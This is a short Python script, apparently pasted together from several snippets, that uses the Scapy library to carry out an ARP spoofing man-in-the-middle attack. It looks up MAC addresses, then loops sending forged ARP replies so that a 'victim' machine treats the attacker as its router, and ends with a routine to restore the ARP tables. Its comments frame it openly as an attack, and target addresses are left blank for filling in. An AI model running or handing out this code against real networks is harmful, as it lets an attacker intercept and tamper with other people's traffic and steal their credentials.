from scapy.all import ARP, Ether, srp

def get_mac(ip):
    """ Get MAC address of an IP """
    arp_request = ARP(pdst=ip)
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
    response, _ = srp(broadcast / arp_request, timeout=2, verbose=False)
    
    if response:
        return response[0][1].hwsrc
    return None

target_ip = ""  # Change to your victim’s IP
router_ip = ""  # Change to your router’s IP

target_mac = get_mac(target_ip)
router_mac = get_mac(router_ip)

print(f"Target MAC: {target_mac}")
print(f"Router MAC: {router_mac}")


from scapy.all import ARP, Ether, send, srp

def get_mac(ip):
    """ Get the MAC address of a given IP """
    arp_request = ARP(pdst=ip)
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast / arp_request
    response = srp(arp_request_broadcast, timeout=2, verbose=False)[0]
    
    if response:
        return response[0][1].hwsrc
    else:
        print(f"[-] No response for {ip}")
        return None

def arp_spoof(target_ip, spoof_ip):
    """ Spoof ARP responses to make the target think we are the router """
    target_mac = get_mac(target_ip)  
    if target_mac is None:
        print("[-] Target MAC not found. Exiting...")
        return
    
    # Create the ARP reply with Ethernet layer
    packet = Ether(dst=target_mac) / ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    
    # Send ARP spoof packet continuously
    try:
        while True:
            send(packet, verbose=False)
            print(f"[+] Sent ARP Reply: {spoof_ip} is-at {target_mac}")
    except KeyboardInterrupt:
        print("\n[!] Stopped ARP Spoofing")

# Redirect target to attacker machine
arp_spoof("", "")



def restore_arp(target_ip, router_ip):
    """ Restore original ARP entries """
    target_mac = get_mac(target_ip)
    router_mac = get_mac(router_ip)

    if target_mac and router_mac:
        packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=router_ip, hwsrc=router_mac)
        send(packet, count=5, verbose=False)
        print(f"[+] Restored ARP for {target_ip}")

# Restore ARP tables after the attack
restore_arp("", "")
